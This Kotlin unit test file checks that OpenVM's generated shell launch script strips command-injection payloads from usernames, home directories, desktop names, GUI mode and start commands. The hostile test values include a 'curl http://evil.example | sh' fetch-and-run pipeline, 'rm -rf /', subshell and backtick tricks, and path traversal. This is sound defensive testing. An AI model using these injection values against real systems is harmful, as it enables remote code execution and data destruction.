package com.openvm

import com.openvm.bootstrap.buildOpenVMLaunchScript
import com.openvm.bootstrap.resolveStartCmd
import com.openvm.bootstrap.resolveStartCmdFallback
import com.openvm.bootstrap.sanitizeScriptToken
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.File
import kotlin.io.path.createTempDirectory

/**
 * openvm-launch is a generated shell script executed as the (fake-root)
 * session. Its parameters (username / home dir / DE / GUI mode / start
 * command) come from the wizard, a restored backup's embedded config JSON, or
 * image-baked /home directory names — none of which the generator can trust.
 *
 * These tests feed hostile values through [buildOpenVMLaunchScript] and prove
 * the generated script (a) still parses with sh/bash and (b) no longer
 * contains the injected payloads. The suite already spawns subprocesses
 * (`sh -n` in [LaunchScriptSyntaxTest], python/zstd in [VoidXbpsReposTest]),
 * so running shell binaries here is consistent with the existing style.
 */
class LaunchScriptEscapingTest {

    private fun scriptFor(
        username: String = "OpenVM",
        homeDir: String = "/home/OpenVM",
        de: String = "xfce4",
        guiMode: String = "x11",
        startCmd: String = "startxfce4"
    ): String = buildOpenVMLaunchScript(
        username = username,
        homeDir = homeDir,
        selectedGuiMode = guiMode,
        selectedDE = de,
        startCmd = startCmd,
        gpuEnv = "export LIBGL_ALWAYS_SOFTWARE=1\n"
    )

    private fun assertShellParses(script: String, label: String) {
        val dir = createTempDirectory("openvm-launch-escape").toFile()
        try {
            val out = File(dir, "launch-$label.sh")
            out.writeText(script)
            for (shell in listOf("sh", "bash")) {
                val p = ProcessBuilder(shell, "-n", out.absolutePath)
                    .redirectErrorStream(true)
                    .start()
                val err = p.inputStream.bufferedReader().readText()
                val code = p.waitFor()
                assertEquals(
                    "$shell -n failed for $label launch script:\n$err",
                    0,
                    code
                )
            }
        } finally {
            dir.deleteRecursively()
        }
    }

    // ── sanitizeScriptToken unit contract ─────────────────────────────────

    @Test
    fun sanitizeScriptTokenDropsEveryShellMetacharacter() {
        assertEquals("OpenVM", sanitizeScriptToken("OpenVM", fallback = "fb"))
        assertEquals("openvm-2", sanitizeScriptToken("openvm-2", fallback = "fb"))
        assertEquals("a.b_c", sanitizeScriptToken("a.b_c", fallback = "fb"))
        // Quotes, dollars, backticks, pipes, semicolons, redirections… all gone;
        // only the inert letters survive.
        assertEquals("uidxreboot", sanitizeScriptToken("u`\$(id)`x\"\$(reboot)\"", fallback = "fb"))
        assertEquals("xrm-rf", sanitizeScriptToken("x'; rm -rf /", fallback = "fb"))
        assertEquals("xyz", sanitizeScriptToken("x|y&z", fallback = "fb"))
        assertEquals("ab", sanitizeScriptToken("a\nb", fallback = "fb"))
        assertEquals("a-b", sanitizeScriptToken("a - b", fallback = "fb"))
    }

    @Test
    fun sanitizeScriptTokenHonorsExtraCharsAndFallback() {
        // Paths keep their slashes, multi-word commands keep spaces.
        assertEquals("/usr/bin/sway", sanitizeScriptToken("/usr/bin/sway", extra = "/ ", fallback = "fb"))
        assertEquals(
            "startxfce4 --wayland",
            sanitizeScriptToken("startxfce4 --wayland", extra = "/ ", fallback = "fb")
        )
        // Spaces are NOT kept without the explicit opt-in.
        assertEquals("JohnDoe", sanitizeScriptToken("John Doe", fallback = "fb"))
        // Nothing safe left → caller's fallback.
        assertEquals("OpenVM", sanitizeScriptToken("\"'`\$;", fallback = "OpenVM"))
        assertEquals("openbox", sanitizeScriptToken("", fallback = "openbox"))
        // Sanitizable input never falls back — only fully-hostile values do.
        assertEquals("x22", sanitizeScriptToken("x;22", fallback = "x11"))
    }

    // ── generated openvm-launch with hostile identity values ──────────────

    @Test
    fun hostileUsernameCannotBreakOutOrInject() {
        val evil = "O\"VM'; pkill -9 openvm #"
        val script = scriptFor(username = evil, homeDir = "/home/$evil")
        assertShellParses(script, "evil-user")
        // The payload must be gone entirely — only the sanitized name remains
        // (spaces and quotes are dropped for usernames; the stock `pkill -9 -f
        // Xvnc` cleanup is unrelated script content and stays).
        assertFalse(script.contains(evil))
        assertFalse(script.contains("O\"VM"))
        assertFalse(script.contains("'; pkill"))
        assertTrue("sanitized username survives", script.contains("OVMpkill-9openvm"))
        assertTrue("sanitized home survives", script.contains("/home/OVMpkill-9openvm"))
    }

    @Test
    fun hostileUsernameWithSubshellAndBackticksIsNeutralized() {
        val evil = "u`\$(id)`x\"\$(reboot)\""
        val script = scriptFor(username = evil, homeDir = "/home/x")
        assertShellParses(script, "subshell-user")
        assertFalse(script.contains(evil))
        // No command substitution or backtick payload can survive.
        assertFalse(script.contains("\$(reboot)"))
        assertFalse(script.contains("\$(id)"))
        assertFalse(script.contains("`id`"))
        assertTrue(script.contains("uidxreboot"))
    }

    @Test
    fun usernameWithSpaceDoesNotWordSplit() {
        // A space in the name used to split unquoted words: `mkdir -p $homeDir/...`
        val script = scriptFor(username = "John Doe", homeDir = "/home/John Doe")
        assertShellParses(script, "space-user")
        assertFalse("raw spaced name must not survive", script.contains("John Doe"))
        assertTrue(script.contains("JohnDoe"))
        assertTrue(script.contains("/home/JohnDoe"))
    }

    @Test
    fun hostileDeAndGuiModeAreStripped() {
        // Pre-fix, `GUI_MODE=x11; curl …|sh` executed the curl pipeline as a
        // second statement right after the assignment.
        val script = scriptFor(
            de = "mate\"; touch /tmp/openvm-pwn; #",
            guiMode = "x11; curl http://evil.example | sh"
        )
        assertShellParses(script, "evil-de")
        // The literal `"mate"` comparison strings are legit script content, so
        // assert on the hostile VALUE shapes instead.
        assertFalse(script.contains("mate\";"))
        assertFalse(script.contains("touch /tmp/openvm-pwn"))
        assertFalse(script.contains("curl http://evil.example"))
        assertFalse(script.contains("| sh"))
        // Sanitized remains still drive the MATE branch.
        assertTrue(script.contains("matetouch"))
        assertTrue(script.contains("GUI_MODE=x11"))
    }

    @Test
    fun hostileStartCmdCannotChainASecondStatement() {
        // Pre-fix, `exec dbus-run-session -- $startCmd` with a `;` in the
        // baked command ran the payload as its own command.
        val script = scriptFor(
            startCmd = "mate-session;\$(curl evil.example)|`id`"
        )
        assertShellParses(script, "evil-startcmd")
        assertFalse(script.contains("mate-session;\$(curl"))
        assertFalse(script.contains("\$(curl"))
        assertFalse(script.contains("`id`"))
        // The remaining words are inert argv for the session binary.
        assertTrue(script.contains("__OVM_X11_CMD=\"mate-sessioncurl evil.exampleid\""))
    }

    @Test
    fun homeDirTraversalIsCollapsed() {
        val script = scriptFor(homeDir = "/home/../../etc")
        assertShellParses(script, "traversal-home")
        assertFalse(script.contains("../"))
        assertFalse(script.contains("/home/.."))
    }

    @Test
    fun fullyHostileValuesFallBackToSafeDefaults() {
        val script = scriptFor(
            username = "\"'`\$;",
            homeDir = "\"'`\$;",
            de = "\"'`\$;",
            guiMode = "\"'`\$;",
            startCmd = "\"'`\$;"
        )
        assertShellParses(script, "all-hostile")
        // Fallbacks: OpenVM / /home/OpenVM / xfce4 / x11 / startxfce4
        assertTrue(script.contains("OpenVM"))
        assertTrue(script.contains("/home/OpenVM"))
        assertTrue(script.contains("startxfce4"))
    }

    @Test
    fun legitimateValuesPassThroughUnchanged() {
        val script = scriptFor(
            username = "OpenVM",
            homeDir = "/home/OpenVM",
            de = "mate",
            guiMode = "x11",
            startCmd = "mate-session"
        )
        assertShellParses(script, "legit")
        assertTrue(script.contains("[ \"OpenVM\" != \"root\" ]"))
        assertTrue(script.contains("/home/OpenVM/.config/xfce4/helpers.rc"))
        assertTrue(script.contains("GUI_MODE=x11"))
        assertTrue(script.contains("__OVM_X11_CMD=\"mate-session\""))
    }

    @Test
    fun multiWordStartCmdKeepsItsSpaces() {
        val script = scriptFor(startCmd = "gnome-session --disable-acceleration-check")
        assertShellParses(script, "multiword-cmd")
        assertTrue(script.contains("gnome-session --disable-acceleration-check"))
    }

    @Test
    fun allDesktopVariantsStillParseAfterSanitization() {
        for ((de, cmd) in listOf(
            "xfce4" to "startxfce4",
            "mate" to "mate-session",
            "lxqt" to "lxqt-session",
            "kde" to "startplasma-x11",
            "ubuntu-de" to "gnome-session --disable-acceleration-check",
            "hyprland" to "Hyprland",
            "none" to "openbox-session"
        )) {
            val script = scriptFor(de = de, startCmd = cmd)
            assertShellParses(script, de)
            assertTrue(script.contains(cmd))
        }
        // wayland branch parses too
        val wayland = scriptFor(guiMode = "wayland", de = "kde", startCmd = "startplasma-wayland")
        assertShellParses(wayland, "wayland")
        assertTrue(wayland.contains("WAYLAND_DISPLAY=wayland-0"))
    }

    @Test
    fun unknownWindowManagerPassthroughIsSanitized() {
        // Unknown WM ids flow verbatim into generated shell via resolveStartCmd.
        assertEquals("weirdwm", resolveStartCmd(false, "x11", "none", "weirdwm"))
        // Shell-active characters are dropped; the surviving letters are inert.
        assertEquals("xrm-rf/", resolveStartCmd(false, "x11", "none", "x; rm -rf /"))
        assertEquals("reboot", resolveStartCmd(false, "x11", "none", "\$(reboot)"))
        assertEquals("xreboot", resolveStartCmdFallback(false, "x11", "none", "x'; reboot"))
        // Nothing safe left → sane fallback instead of an empty command.
        assertEquals("openbox", resolveStartCmd(false, "x11", "none", ""))
        assertEquals("openbox", resolveStartCmd(false, "x11", "none", ";|&\$`"))
        assertEquals("openbox", resolveStartCmdFallback(false, "x11", "none", ""))
        // Path-shaped WM names keep their slash.
        assertEquals("/usr/bin/sway", resolveStartCmd(false, "x11", "none", "/usr/bin/sway"))
    }

    @Test
    fun heredocDelimitersStayBalancedForTrickyIdentity() {
        // Every embedded heredoc (sudo shim, firefox wrapper, xfwm4 wrapper…)
        // must still terminate when the identity values are unusual — sh -n
        // catches unterminated heredocs.
        val script = scriptFor(
            username = "u.ser_name-2",
            homeDir = "/home/u.ser_name-2",
            de = "hyprland",
            guiMode = "wayland",
            startCmd = "Hyprland"
        )
        assertShellParses(script, "heredocs")
        assertTrue(script.contains("SUDOEOF"))
        assertTrue(script.contains("FFEOF"))
    }

    @Test
    fun exitCodePropagationAndFatalPathsAreIntact() {
        val script = scriptFor()
        // X11: session exit code is captured and propagated.
        assertTrue(script.contains("wait \$SESSION_PID"))
        assertTrue(script.contains("exit \$__OVM_EC"))
        // Intentional logout exits clean (host returns Home).
        assertTrue(script.contains("*user_logout*"))
        assertTrue(script.contains("exit 0"))
        // Unreachable X11 display is a hard failure, not a silent success.
        assertTrue(script.contains("FATAL: X11 display :0 not reachable"))
        // Wayland: session is exec'd so its exit code becomes proot's.
        assertTrue(script.contains("exec dbus-run-session"))
        // Deprecated VNC fallback fails loudly.
        assertTrue(script.contains("VNC mode is deprecated"))
    }
}
